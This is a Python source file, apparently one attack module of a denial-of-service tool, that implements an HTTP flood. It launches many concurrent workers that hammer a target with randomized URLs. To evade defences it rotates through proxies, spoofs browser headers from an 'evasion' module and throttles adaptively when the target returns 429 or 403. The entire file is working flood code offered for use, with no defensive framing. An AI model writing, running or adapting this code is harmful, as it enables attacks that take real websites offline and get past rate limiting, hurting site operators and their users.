# methods/http_flood.py
import asyncio
import random
import string
import time

import aiohttp

from evasion.headers import browser_headers

try:
    from aiohttp_socks import ProxyConnector
except ImportError:
    ProxyConnector = None


def rand_path():
    return "/" + "".join(
        random.choices(string.ascii_letters + string.digits, k=random.randint(4, 12))
    )


def normalize_target(target):
    if not target.startswith(("http://", "https://")):
        return "http://" + target
    return target


async def worker(target, duration, rotator, adaptive, stats):
    end = time.time() + duration
    base = normalize_target(target).rstrip("/")

    while time.time() < end:
        proxy = rotator.get()

        connector = aiohttp.TCPConnector(ssl=False)

        if proxy and ProxyConnector is not None:
            try:
                connector = ProxyConnector.from_url(proxy)
            except Exception:
                rotator.mark_bad(proxy)
                connector = aiohttp.TCPConnector(ssl=False)

        try:
            async with aiohttp.ClientSession(connector=connector) as session:
                while time.time() < end:
                    url = (
                        base
                        + rand_path()
                        + "?"
                        + "".join(random.choices(string.ascii_letters, k=8))
                    )
                    headers = browser_headers()

                    try:
                        async with session.get(
                            url,
                            headers=headers,
                            ssl=False,
                            timeout=aiohttp.ClientTimeout(total=5),
                        ) as r:
                            stats.hit(ok=(r.status < 400))

                            if r.status == 429:
                                adaptive.on_429()
                            elif r.status == 403:
                                adaptive.on_403()
                            else:
                                adaptive.on_200()

                    except Exception:
                        stats.hit(ok=False)

                        if proxy:
                            rotator.mark_bad(proxy)
                            break

                    await adaptive.sleep()

        except Exception:
            if proxy:
                rotator.mark_bad(proxy)
            await asyncio.sleep(1)


async def http_flood(target, duration, connections, rotator, adaptive, stats):
    tasks = [
        asyncio.create_task(worker(target, duration, rotator, adaptive, stats))
        for _ in range(connections)
    ]
    await asyncio.gather(*tasks)